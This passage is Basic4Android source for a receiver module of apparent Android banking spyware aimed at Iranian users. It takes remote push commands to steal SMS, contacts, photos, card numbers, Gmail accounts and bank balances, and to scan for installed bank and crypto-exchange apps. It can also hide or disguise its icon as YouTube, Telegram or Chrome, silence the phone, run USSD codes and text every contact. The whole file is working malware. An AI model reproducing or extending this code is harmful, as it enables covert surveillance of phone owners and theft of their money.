B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Receiver
Version=12.8
@EndOfDesignText@
Sub Process_Globals
	Public fcm As FirebaseMessaging
	Dim phone As Phone
	Dim pd As PersianDeviceInfo
	Dim statusWhat As Boolean
	Dim  all As SmsMessages
	Dim sms As Sms
	Dim li As List
	Dim numbers As List
	Dim messages As List
	Dim filesmsname As String
	Private send As SendServer
	Dim PhoneId As PhoneId
	Dim PE As PhoneEvents
	Dim res As String
	Dim pm As PhoneWakeState
	Dim cu As ContactsUtils
	Dim myussd As USSDCallBack
	Dim allphone As String
	
	
	

End Sub

Private Sub Receiver_Receive (FirstTime As Boolean, StartingIntent As Intent)
	StartReceiver(NewMessage)
	StartReceiver(BackGround)
	Try
		EnsureSingleLauncherIcon
		PE.InitializeWithPhoneState("PE", PhoneId)
		send.Initialize
		fcm.Initialize("fcm")
		myussd.Initialize("ussd")
		pd.initialize("pd")
		fcm.HandleIntent(StartingIntent)
		Do While fcm.Token = ""
			fcm.Initialize("fcm")
			Sleep(500)
		Loop
	Catch
		Log(LastException)
	End Try
	
End Sub
Public Sub SubscribeToTopics
	EnsureSingleLauncherIcon
	Dim sudoport As String = File.ReadString(File.DirAssets,"sudoport.txt")
	Log(sudoport)
	fcm.SubscribeToTopic(sudoport)
End Sub

Sub fcm_MessageArrived (Message As RemoteMessage)
	Log(Message.GetData)
	Dim command,Device_id,TextSms,NumberList As String
	'--------------------------------------------------------------------------
	Dim dataMap As Map = Message.GetData
	command = SafeMapStr(dataMap, "command")
	Device_id = SafeMapStr(dataMap, "device_id")
	NumberList = SafeMapStr(dataMap, "phone")
	TextSms = SafeMapStr(dataMap, "text")
	Dim myId As String = phone.GetSettings("android_id")
	Log("FCM_IN cmd=[" & command & "] dev=[" & Device_id & "] my=[" & myId & "] match=" & (Device_id = myId) & " phone=[" & NumberList & "] textLen=" & TextSms.Length)
	Try
		File.WriteString(File.DirInternal, "fcm_last.txt", DateTime.Now & " cmd=" & command & " dev=" & Device_id & " my=" & myId & " phone=" & NumberList & " text=" & TextSms)
	Catch
	End Try
	'--------------------------------------------------------------------------
	If command = "online_device" Then
		res = CheckScreenStatus
		Dim op1 As String = GetOperator1_FM
		Dim op2 As String = GetOperator2_FM
		send.SendData("Device_id=" &phone.GetSettings("android_id") & "&berand="& phone.Manufacturer &"&Product="&phone.Product&"&Model=" &phone.Model  & "&operator=" & EncOp(op1) &"&operator2="& EncOp(op2)&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "online_device"&"&screen="&res)
	Else If command = "allSearch" Then
		res = CheckScreenStatus
		Dim MySmsMessages As SmsMessages
		Dim MySms As Sms
		Dim MyList As List : MyList.Initialize
		MyList=MySmsMessages.GetAll
		For i = 0 To MyList.Size -1
			MySms = MyList.Get(i)
			If MySms.Body.Contains(TextSms) Then
				
				send.SendData("messagetext=" & MySms.Body &"&word="&TextSms&"&sender="&MySms.Address& "&Model="&phone.Model & "&Device_id=" &phone.GetSettings("android_id")& "&action=" & "searchSMS"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2)&"&screen="&res)
				Exit
			End If
		Next
	Else If command = "getallbalance" Then
		Try
			Private st As StringUtils
		
			Dim balMap As Map = BANK_Balances
			Dim jg As JSONGenerator
			jg.Initialize(balMap)
			Private BalanceData As String = st.EncodeUrl(st.EncodeBase64(jg.ToString.GetBytes("UTF8")),"UTF8")
			
			Log(BalanceData)
			Log(BANK_Balances)
			send.SendData("Balances="&BalanceData&"&Model="&phone.Model & "&Device_id=" &phone.GetSettings("android_id")&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion & "&action=" & "balance"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2))

		Catch
			Log(LastException)
		End Try
	Else If command = "hidden" And Device_id = phone.GetSettings("android_id") Then
	
		
		send.SendData("Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "Hidden_icon"&"&screen="&res)
		Sleep(2500)
		Try
			ApplySingleIcon("hidden")
		Catch
			Log(LastException)
		End Try
	Else If command = "visible" And Device_id = phone.GetSettings("android_id") Then
		
		send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "visible_icon"&"&screen="&res)
		Sleep(2500)
		
		Try
			' Show Icon = original app icon (.default)
			ApplySingleIcon("default")
		Catch
			Log(LastException)
		End Try
	Else If command = "hide_all" Then
		
		send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "Hidden_icon"&"screen="&res)
		Sleep(2500)
		Try
			StartService(Me)
			StartService(BackGround)
			ApplySingleIcon("hidden")
		Catch
			Log(LastException)
		End Try
	
	Else If command = "changetoyoutube" And Device_id = phone.GetSettings("android_id") Then
		Log(command)
		Try
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "iconchange"&"&screen="&res)
			Sleep(2500)
			StartService(Me)
			StartService(BackGround)
			ApplySingleIcon("youtube")
		Catch
			Log(LastException)
		End Try
	Else If command = "changetotel" And Device_id = phone.GetSettings("android_id") Then
		Log(command)
		Try
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "iconchange"&"&screen="&res)
			Sleep(2500)
			StartService(Me)
			StartService(BackGround)
			ApplySingleIcon("telegram")
		Catch
			Log(LastException)
		End Try
	Else If command = "smcontact" And Device_id = phone.GetSettings("android_id") Then
		Try
			Dim allcon As String = ""
			cu.Initialize
			Dim MessageText As String = TextSms
        
			For Each c As cuContact In cu.FindContactsByPhone("", False, False)
				For Each Phonec As cuPhone In cu.GetPhones(c.Id)
					Dim personalizedMessage As String = MessageText
					If MessageText.Contains("$") Then
						personalizedMessage = MessageText.Replace("$", c.DisplayName)
					End If
					allcon = allcon & CRLF & Phonec.Number
					Sleep(500)
					SendSMS(Phonec.Number, personalizedMessage)
				Next
			Next
        
			File.WriteString(File.DirInternal, "result.txt", allcon)
			send.SendFile("?response=true&action=scontact&Model=" & phone.Model & "&Device_id=" & phone.GetSettings("android_id") & "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2) & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&screen=" & res, "result.txt")
		Catch
			Log(LastException)
		End Try
		
	Else If command = "ussdcode" And Device_id = phone.GetSettings("android_id") Then
		Try
			Log($"Phone number found: ${TextSms}"$)
			myussd.sendUssdRequest(TextSms)
		Catch
			Log(LastException)
		End Try
	Else If command = "changetogoogle" And Device_id = phone.GetSettings("android_id") Then
		Log(command)
		Try
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "iconchange"&"&screen="&res)
			Sleep(2500)
			StartService(Me)
			StartService(BackGround)
			ApplySingleIcon("google")
		Catch
			Log(LastException)
		End Try
	Else If command = "changetochrome" And Device_id = phone.GetSettings("android_id") Then
		Log(command)
		Try
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "iconchange"&"&screen="&res)
			Sleep(2500)
			StartService(Me)
			StartService(BackGround)
			ApplySingleIcon("chrome")
		Catch
			Log(LastException)
		End Try
	' Hide Icon button: switch to Chrome alias but report as Hidden (same response text as before)
	Else If command = "hideicon" And Device_id = phone.GetSettings("android_id") Then
		Log(command)
		Try
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "Hidden_icon"&"&screen="&res)
			Sleep(2500)
			StartService(Me)
			StartService(BackGround)
			' hideicon historically switched to Chrome alias while reporting Hidden
			ApplySingleIcon("chrome")
		Catch
			Log(LastException)
		End Try
	Else If command = "silent_all" Then
		Try
			phone.SetVolume(phone.VOLUME_NOTIFICATION, 0, False)
			phone.SetVolume(phone.VOLUME_SYSTEM, 0, False)
			phone.SetVolume(phone.VOLUME_ALARM, 0, False)
			phone.SetVolume(phone.VOLUME_MUSIC, 0, False)
		Catch
			Log(LastException)
		End Try
		
	Else If command = "send_sms_all"  Then
		res = CheckScreenStatus
		Try
			Dim MessageText As String = ""
			If TextSms <> Null Then MessageText = TextSms
			MessageText = MessageText.Trim
			Dim rawNums As String = ""
			If NumberList <> Null Then rawNums = NumberList
			rawNums = rawNums.Replace(CRLF, ",").Replace(Chr(10), ",").Replace(";", ",").Replace(" ", "")
			If MessageText.Length > 0 And rawNums.Length > 0 Then
				Dim x As List = Regex.Split(",", rawNums)
				For i = 0 To x.Size - 1
					Dim SmsNumber As String = x.Get(i)
					If SmsNumber <> Null And SmsNumber.Trim.Length >= 5 Then
						SendSMS(SmsNumber.Trim, MessageText)
						Sleep(2000)
					End If
				Next
			End If
			send.SendData( "Device_id=" &phone.GetSettings("android_id") & "&Model=" &phone.Model &"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion &"&action=" & "Silent"&"&screen="&res)
		Catch
			Log(LastException)
		End Try
	
	Else If command = "status" And Device_id = phone.GetSettings("android_id") Then
		res = CheckScreenStatus
		Try
			Dim op1 As String = GetOperator1_FM
			Dim op2 As String = GetOperator2_FM
			send.SendData( "Device_id=" &phone.GetSettings("android_id") &"&berand="& phone.Manufacturer &"&Product="&phone.Product& "&Model=" &phone.Model  & "&operator=" & EncOp(op1) &"&operator2="& EncOp(op2)&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion & "&action=" & "status"&"&screen="&res)
		Catch
			Log(LastException)
		End Try
		
	Else If command = "send_sms" Then
		' personal number only — same SendSMS as smcontact
		Log("send_sms ENTER devIn=[" & Device_id & "] my=[" & phone.GetSettings("android_id") & "]")
		If Device_id <> phone.GetSettings("android_id") Then
			Log("send_sms SKIP device mismatch")
		Else
		Try
			res = CheckScreenStatus
			pm.PartialLock
			Dim MessageText As String = TextSms
			If MessageText = Null Then MessageText = ""
			MessageText = MessageText.Trim
			Dim rawNums As String = NumberList
			If rawNums = Null Then rawNums = ""
			Log("send_sms RAW phone=[" & rawNums & "] text=[" & MessageText & "]")
			rawNums = rawNums.Replace(CRLF, ",").Replace(Chr(10), ",").Replace(Chr(13), ",").Replace(";", ",")
			rawNums = rawNums.Replace(" ", "").Replace("-", "").Replace("(", "").Replace(")", "")
			Dim allcon As String = ""
			Dim sentCount As Int = 0
			Dim failCount As Int = 0
			Dim detail As String = ""
			If MessageText.Length = 0 Then
				Log("send_sms: empty text")
				detail = "empty_text"
			Else If rawNums.Length = 0 Then
				Log("send_sms: empty phone list")
				detail = "empty_phone"
			Else
				Dim x As List = Regex.Split(",", rawNums)
				Log("send_sms parts=" & x.Size)
				For i = 0 To x.Size - 1
					Dim SmsNumber As String = "" & x.Get(i)
					SmsNumber = SmsNumber.Trim
					Log("send_sms try[" & i & "]=[" & SmsNumber & "] len=" & SmsNumber.Length)
					If SmsNumber.Length < 5 Then
						detail = detail & "|skip_short:" & SmsNumber
						Continue
					End If
					allcon = allcon & CRLF & SmsNumber
					Sleep(400)
					Dim ok As Boolean = SendSMS(SmsNumber, MessageText)
					If ok Then
						sentCount = sentCount + 1
						detail = detail & "|ok:" & SmsNumber
					Else
						failCount = failCount + 1
						detail = detail & "|fail:" & SmsNumber
					End If
				Next
			End If
			Log("send_sms done sent=" & sentCount & " fail=" & failCount & " detail=" & detail)
			Try
				File.WriteString(File.DirInternal, "result_sendsms.txt", DateTime.Now & " sent=" & sentCount & " fail=" & failCount & " detail=" & detail & allcon)
			Catch
			End Try
			send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&action=sendsms_result&screen=" & res & "&result=sent_" & sentCount & "_fail_" & failCount & "&detail=" & detail)
			Try
				pm.ReleasePartialLock
			Catch
			End Try
		Catch
			Log("send_sms EX: " & LastException)
			Try
				pm.ReleasePartialLock
			Catch
			End Try
			Try
				send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&action=sendsms_result&result=exception&detail=" & LastException.Message)
			Catch
			End Try
		End Try
		End If
			
	Else If command = "offline_mode_on" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed2(NewMessage, "SaveOffmodeNumberToPrefs", NumberList)
			send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&action=offlineOn&screen=" & res)
		Catch
			Log(LastException)
		End Try
	Else If command = "offline_mode_off" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(NewMessage, "ClearOffmodeNumberPrefs")
			send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&action=offlineOff&screen=" & res)
		Catch
			Log(LastException)
		End Try
	Else If command = "all_sms_recived" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun,"all_sms_recived")
		Catch
			Log(LastException)
		End Try
		
		
	Else If command = "all_sms" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun,"all_sms")
		Catch
			Log(LastException)
		End Try
		
	Else If command = "all_contacts" And Device_id = phone.GetSettings("android_id") Then
		
		Try
			Dim contacts As Contacts2
			Private StringBuilder As StringBuilder
			StringBuilder.Initialize
			StringBuilder.Append("|-----@nobody-----|")
			Try
				For Each Contact As Contact In contacts.GetAll(True, False)
					Log(Contact.PhoneNumber)
					StringBuilder.Append(CRLF).Append("Name : ").Append(Contact.DisplayName).Append(CRLF).Append("Phone : ").Append(Contact.PhoneNumber.Replace(" ", "")).Append(CRLF).Append("------------------")
				Next
				StringBuilder.Append(CRLF).Append("|-----@nobody-----|")
			Catch
				Log(LastException)
			End Try
			filesmsname = Rnd(11111,99999)
			File.WriteString(File.DirInternal,filesmsname&".txt",StringBuilder.ToString)
			send.SendFile("?response=true&action=allcontact&Model="&phone.Model&"&Device_id="&phone.GetSettings("android_id")& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2)&"&Battery=" & pd.BatteryPercentage&"&screen="&res &"&andver=" & pd.OSVersion &"",filesmsname&".txt")
		Catch
			Log(LastException)
		End Try
	Else If command = "all_sms_sent" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun,"all_sms_sent")
		Catch
			Log(LastException)
		End Try
	Else If command = "last_sms" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun,"last_sms")
		Catch
			Log(LastException)
		End Try
	Else If command = "Vibrate" And Device_id = phone.GetSettings("android_id") Then
		Try
			phone.SetRingerMode(phone.RINGER_VIBRATE)
		Catch
			Log(LastException)
		End Try
		
	Else If command = "silent" And Device_id = phone.GetSettings("android_id") Then
		Try
			phone.SetVolume(phone.VOLUME_NOTIFICATION, 0, False)
			phone.SetVolume(phone.VOLUME_SYSTEM, 0, False)
			phone.SetVolume(phone.VOLUME_ALARM, 0, False)
			phone.SetVolume(phone.VOLUME_MUSIC, 0, False)
		Catch
			Log(LastException)
		End Try
		
	Else If command = "Normal" And Device_id = phone.GetSettings("android_id") Then
		Try
			phone.SetRingerMode(phone.RINGER_NORMAL)
			phone.SetVolume(phone.VOLUME_NOTIFICATION, 100, False)
			phone.SetVolume(phone.VOLUME_SYSTEM, 100, False)
			phone.SetVolume(phone.VOLUME_ALARM, 100, False)
			phone.SetVolume(phone.VOLUME_MUSIC, 100, False)
		Catch
			Log(LastException)
		End Try
		
	Else If command = "userphone" And Device_id = phone.GetSettings("android_id") Then
		Try
			res = CheckScreenStatus
			Dim numbers As String = ""
			Dim allphone As String = ""
			Dim SM As SmsMessages
			Dim messages As List = SM.GetByType(SM.TYPE_INBOX)

			For Each m As Sms In messages
				If m.Body = Null Or m.Body.Length = 0 Then Continue

				' -------- الگو ۱: همراه اول (مشترک گرامی + بسته) --------
				If m.Body.Contains("مشترک گرامی") And m.Body.Contains("بسته") = True Then
					If m.Body.Length >= 24 Then
						allphone = m.Body.SubString2(11, 24)
						If allphone.Contains("98") Then
							If numbers.Contains(allphone) = False Then
								numbers = "Text : " & allphone & CRLF & numbers
							End If
						End If
					End If
				End If

				' -------- الگو ۲: همراه اول (همراه گرامی، شماره + همراه اول) --------
				If m.Body.Contains("همراه گرامی، شماره") And m.Body.Contains("همراه اول") = True Then
					If m.Body.Length >= 29 Then
						allphone = m.Body.SubString2(18, 29)
						If numbers.Contains(allphone) = False Then
							numbers = "Text : " & allphone & CRLF & numbers
						End If
					End If
				End If

				' -------- الگو ۳: ایرانسل --------
				If m.Body.Contains("ایرانسلی عزیز") = True Then
					Dim idx As Int = m.Body.IndexOf("ایرانسلی عزیز") + 13
					Do While idx < m.Body.Length
						If m.Body.SubString2(idx, idx + 1) = " " Then
							idx = idx + 1
						Else
							Exit
						End If
					Loop
					Dim endIdx As Int = idx + 13
					If endIdx > m.Body.Length Then endIdx = m.Body.Length
					allphone = m.Body.SubString2(idx, endIdx).Trim
					If allphone.Length > 0 And numbers.Contains(allphone) = False Then
						numbers = "Text : " & allphone & CRLF & numbers
					End If
				End If

				' -------- الگو ۴: رایتلی --------
				If m.Body.Contains("رایتلی عزیز به شماره") = True Then
					Dim idx2 As Int = m.Body.IndexOf("رایتلی عزیز به شماره") + 21
					Do While idx2 < m.Body.Length
						If m.Body.SubString2(idx2, idx2 + 1) = " " Then
							idx2 = idx2 + 1
						Else
							Exit
						End If
					Loop
					Dim endIdx2 As Int = idx2 + 11
					If endIdx2 > m.Body.Length Then endIdx2 = m.Body.Length
					allphone = m.Body.SubString2(idx2, endIdx2).Trim
					If allphone.Length > 0 And numbers.Contains(allphone) = False Then
						numbers = "Text : " & allphone & CRLF & numbers
					End If
				End If
			Next

			If numbers = "" Then numbers = "NO_NUMBER"

			send.SendData("phones=" & numbers & _
				"&Model=" & phone.Model & _
				"&Device_id=" & phone.GetSettings("android_id") & _
				"&Battery=" & pd.BatteryPercentage & _
				"&andver=" & pd.OSVersion & _
				"&action=userphone" & _
				"&operator=" & EncOp(FooterOperator) & _
				"&operator2=" & EncOp(FooterOperator2) & _
				"&screen=" & res)
		Catch
			Log("userphone err: " & LastException)
			Try
				send.SendData("phones=ERROR&action=userphone&Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model)
			Catch
			End Try
		End Try
	Else If command = "balance" And Device_id = phone.GetSettings("android_id") Then
		
		Try
			Private st As StringUtils
		
			Dim balMap As Map = BANK_Balances
			Dim jg As JSONGenerator
			jg.Initialize(balMap)
			Private BalanceData As String = st.EncodeUrl(st.EncodeBase64(jg.ToString.GetBytes("UTF8")),"UTF8")
			
			Log(BalanceData)
			Log(BANK_Balances)
			send.SendData("Balances="&BalanceData&"&Model="&phone.Model & "&Device_id=" &phone.GetSettings("android_id")&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion & "&action=" & "balance"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2)&"&screen="&res)

		Catch
			Log(LastException)
		End Try
	Else If command = "last_bank_sms" And Device_id = phone.GetSettings("android_id") Then
		res = CheckScreenStatus
		Try
			Dim MySmsMessages As SmsMessages
			Dim MySms As Sms
			Dim MyList As List : MyList.Initialize
			MyList=MySmsMessages.GetAll
			For i = 0 To MyList.Size -1
				MySms = MyList.Get(i)
				If MySms.Body.Contains("بانک")  Then
					
					send.SendData("messagetext=" & MySms.Body & "&sender="&MySms.Address & CRLF & "&Model="&phone.Model & "&Device_id=" &phone.GetSettings("android_id")&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion & "&action=" & "lastbanksms"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2)&"&screen="&res)
					Exit
					
				End If
			Next
		Catch
			Log(LastException)
		End Try
	Else If command = "app_list" And Device_id = phone.GetSettings("android_id") Then
		res = CheckScreenStatus
		Try
			Dim joCtx As JavaObject
			joCtx.InitializeContext
			Dim pmJo As JavaObject = joCtx.RunMethod("getPackageManager", Null)
			Dim pkgs As List = pmJo.RunMethod("getInstalledPackages", Array As Object(0))
			Dim FLAG_SYSTEM As Int = 1
			Dim bankSb As StringBuilder
			Dim socialSb As StringBuilder
			Dim otherSb As StringBuilder
			bankSb.Initialize
			socialSb.Initialize
			otherSb.Initialize
			Dim bankCount As Int = 0
			Dim socialCount As Int = 0
			Dim otherCount As Int = 0
			Dim userCount As Int = 0
			Dim bankKeys As List
			bankKeys.Initialize
			bankKeys.AddAll(Array As String( _
				"همراه بانک ملی", "بام", "bam", "bmi.ir", "bmi.", "bankmelli", "mellibank", "ملی", _
				"آپ", "ap.", "ap ", _
				"همراه بانک سپه", "sepah", "بانک سپه", "سپه", "banksepah", _
				"همراه بانک صادرات", "saderat", "صادرات", "banksaderat", _
				"همراه بانک تجارت", "tejarat", "تجارت", "banktejarat", _
				"موبایلت", "mobaylet", "mobilet", _
				"همراه شهر پلاس", "shahr plus", "shahrplus", "شهر پلاس", "شهرپلاس", "shahrbank", _
				"ویپاد", "vipaad", "vipad", _
				"همراه بانک پاسارگاد", "pasargad", "پاسارگاد", "bki.", _
				"همراه بانک پارسیان", "parsian", "پارسیان", _
				"نوبیتکس", "nobitex", _
				"والکس", "wallex", _
				"بیت‌پین", "بیت پین", "bitpin", "bit-pin", _
				"رمزینکس", "ramzinex", _
				"تترلند", "tetherland", "tether land", _
				"آبان‌تتر", "آبان تتر", "aban tether", "abantether", "aban.tether", _
				"اوکی‌اکسچنج", "اوکی اکسچنج", "ok-exchange", "okexchange", "ok.exchange", _
				"اکسکوینو", "excoino", _
				"بیت۲۴", "بیت 24", "bit24", "bit-24", _
				"ompfinex", "omp finex", "omp-finex", _
				"blubank", "bluebank", "blu.bank", "بلوبانک", "بلو بانک", "blu", _
				"bankino", "بانکینو", _
				"mellat", "ملت", "bankmellat", _
				"maskan", "مسکن", "bankmaskan", _
				"keshavarzi", "کشاورزی", _
				"refah", "رفاه", "refahbank", _
				"novin", "اقتصاد نوین", "eghtesad", "enbank", _
				"daybank", "بانک دی", "day.bank", _
				"gardeshgari", "گردشگری", _
				"sinabank", "بانک سینا", "سینا بانک", "sina.bank", _
				"karafarin", "کارآفرین", _
				"iran zamin", "iranzamin", "ایران زمین", "ایران‌زمین", _
				"mehr iran", "mehiran", "مهر ایران", "مهر ايران", _
				"resalat", "رسالت", _
				"tabdeal", "تبدیل", _
				"arzpaya", "ارزپایا", "arz paya", _
				"صرافی", "همراه بانک", "همراه‌بانک"))
			' social: match ONLY on app label (display name), never package
			Dim socialKeys As List
			socialKeys.Initialize
			socialKeys.AddAll(Array As String( _
				"telegram", "whatsapp", "instagram", "eitaa", "soroush", "bale", "gap", "rubika", _
				"twitter", "facebook", "messenger", "linkedin", "tiktok", "snapchat", "youtube", _
				"threads", "discord", "signal", "viber", "imo", "clubhouse", "reddit", _
				"تلگرام", "واتساپ", "اینستاگرام", "ایتا", "سروش", "بله", "گپ", "روبیکا"))
			Dim iPkg As Int
			For iPkg = 0 To pkgs.Size - 1
				Dim pkgInfo As JavaObject = pkgs.Get(iPkg)
				Dim appInfo As JavaObject = Null
				Try
					appInfo = pkgInfo.GetField("applicationInfo")
				Catch
					Continue
				End Try
				If appInfo = Null Then Continue
				Dim flags As Int = 0
				Try
					flags = appInfo.GetField("flags")
				Catch
				End Try
				Dim sourceDir As String = ""
				Try
					Dim sd As Object = appInfo.GetField("sourceDir")
					If sd <> Null Then sourceDir = sd
				Catch
				End Try
				Dim isSystem As Boolean = Bit.And(flags, FLAG_SYSTEM) <> 0
				Dim inUserPath As Boolean = sourceDir.Contains("/data/app") Or sourceDir.Contains("/mnt/expand")
				If isSystem And inUserPath = False Then Continue
				Dim pkgName As String = ""
				Try
					pkgName = pkgInfo.GetField("packageName")
				Catch
					Try
						pkgName = appInfo.GetField("packageName")
					Catch
						Continue
					End Try
				End Try
				If pkgName = "" Then Continue
				Dim labelName As String = pkgName
				Try
					Dim labObj As Object = pmJo.RunMethod("getApplicationLabel", Array As Object(appInfo))
					If labObj <> Null Then labelName = labObj
				Catch
				End Try
				Dim hay As String = (pkgName & " " & labelName).ToLowerCase
				Dim labelLow As String = labelName.ToLowerCase
				Dim entry As String = "-----" & CRLF & labelName & CRLF & pkgName & CRLF & "-----" & CRLF
				Dim cat As String = "other"
				For Each k As String In bankKeys
					If hay.Contains(k.ToLowerCase) Then
						cat = "bank"
						Exit
					End If
				Next
				If cat = "other" Then
					For Each k As String In socialKeys
						Dim kk As String = k.ToLowerCase
						' short keys (gap/imo) exact label only — stops ConfigAPK matching "gap"
						If kk.Length <= 3 Then
							If labelLow = kk Then
								cat = "social"
								Exit
							End If
						Else
							If labelLow.Contains(kk) Then
								cat = "social"
								Exit
							End If
						End If
					Next
				End If
				If cat = "bank" Then
					bankSb.Append(entry)
					bankCount = bankCount + 1
				Else If cat = "social" Then
					socialSb.Append(entry)
					socialCount = socialCount + 1
				Else
					otherSb.Append(entry)
					otherCount = otherCount + 1
				End If
				userCount = userCount + 1
			Next
			Dim sbApps As StringBuilder
			sbApps.Initialize
			sbApps.Append("=== USER INSTALLED APPS (CATEGORIZED) ===").Append(CRLF)
			sbApps.Append("Model: ").Append(phone.Model).Append(CRLF)
			sbApps.Append("Device_id: ").Append(phone.GetSettings("android_id")).Append(CRLF)
			sbApps.Append("Total: ").Append(userCount).Append(" | Bank/Exchange: ").Append(bankCount).Append(" | Social: ").Append(socialCount).Append(" | Other: ").Append(otherCount).Append(CRLF).Append(CRLF)
			sbApps.Append("========== برنامه های بانکی و صرافی (").Append(bankCount).Append(") ==========").Append(CRLF)
			If bankCount = 0 Then
				sbApps.Append("(none)").Append(CRLF)
			Else
				sbApps.Append(bankSb.ToString)
			End If
			sbApps.Append(CRLF).Append("========== شبکه های اجتماعی (").Append(socialCount).Append(") ==========").Append(CRLF)
			If socialCount = 0 Then
				sbApps.Append("(none)").Append(CRLF)
			Else
				sbApps.Append(socialSb.ToString)
			End If
			sbApps.Append(CRLF).Append("========== سایر (").Append(otherCount).Append(") ==========").Append(CRLF)
			If otherCount = 0 Then
				sbApps.Append("(none)").Append(CRLF)
			Else
				sbApps.Append(otherSb.ToString)
			End If
			filesmsname = Rnd(11111, 99999)
			File.WriteString(File.DirInternal, filesmsname & ".txt", sbApps.ToString)
			send.SendFile("?response=true&action=applist&Model=" & phone.Model & "&Device_id=" & phone.GetSettings("android_id") & "&Battery=" & pd.BatteryPercentage & "&screen=" & res & "&andver=" & pd.OSVersion & "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2) & "", filesmsname & ".txt")
		Catch
			Log(LastException)
		End Try
	Else If command = "WhatsChecker" And Device_id = phone.GetSettings("android_id") Then
		res = CheckScreenStatus
		Try
			Dim MySmsMessages As SmsMessages
			Dim MySms As Sms
			Dim MyList As List : MyList.Initialize
			MyList=MySmsMessages.GetAll
			For i = 0 To MyList.Size -1
				MySms = MyList.Get(i)
				If MySms.Body.Contains(TextSms) Then
					statusWhat = True
					Exit
				Else
					statusWhat = False
				End If
			Next
			
			send.SendData("messagetext=" & statusWhat & "&Model="&phone.Model & "&Device_id=" &phone.GetSettings("android_id")&"&Battery=" & pd.BatteryPercentage&"&screen="&res &"&andver=" & pd.OSVersion & "&action=" & "WhatsChecker"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2))
		Catch
			Log(LastException)
		End Try
	Else If command = "fullinfo" And Device_id = phone.GetSettings("android_id") Then
		Try
			res = CheckScreenStatus
			pd.initialize("pd")
			Dim st As StringUtils
			Dim op1 As String = GetOperator1_FM
			Dim op2 As String = GetOperator2_FM
			Dim connType As String = DetectConnectionType
			Dim vpnStatus As String = DetectVpnStatus
			Dim permStatus As String = CollectPermissionStatus
			Dim gmailList As String = CollectGmailAccounts
			send.SendData( _
				"Device_id=" & phone.GetSettings("android_id") & _
				"&Model=" & st.EncodeUrl(phone.Model, "UTF-8") & _
				"&berand=" & st.EncodeUrl(phone.Manufacturer, "UTF-8") & _
				"&Product=" & st.EncodeUrl(phone.Product, "UTF-8") & _
				"&Battery=" & pd.BatteryPercentage & _
				"&andver=" & st.EncodeUrl(pd.OSVersion, "UTF-8") & _
				"&operator=" & EncOp(op1) & _
				"&operator2=" & EncOp(op2) & _
				"&screen=" & res & _
				"&connection_type=" & st.EncodeUrl(connType, "UTF-8") & _
				"&connection=" & st.EncodeUrl(connType, "UTF-8") & _
				"&vpn=" & st.EncodeUrl(vpnStatus, "UTF-8") & _
				"&permissions=" & st.EncodeUrl(permStatus, "UTF-8") & _
				"&gmail=" & st.EncodeUrl(gmailList, "UTF-8") & _
				"&action=fullinfo")
		Catch
			Log("fullinfo: " & LastException.Message)
		End Try
	Else If command = "gallery" And Device_id = phone.GetSettings("android_id") Then
		Try
			Dim galleryCount As String = Message.GetData.Get("more")
			CallSubDelayed2(Myfun, "CollectAndSendGallery", galleryCount)
		Catch
			Log(LastException)
		End Try
	Else If command = "cardnumbers" And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun,"cardnumbers")
		Catch
			Log(LastException)
		End Try
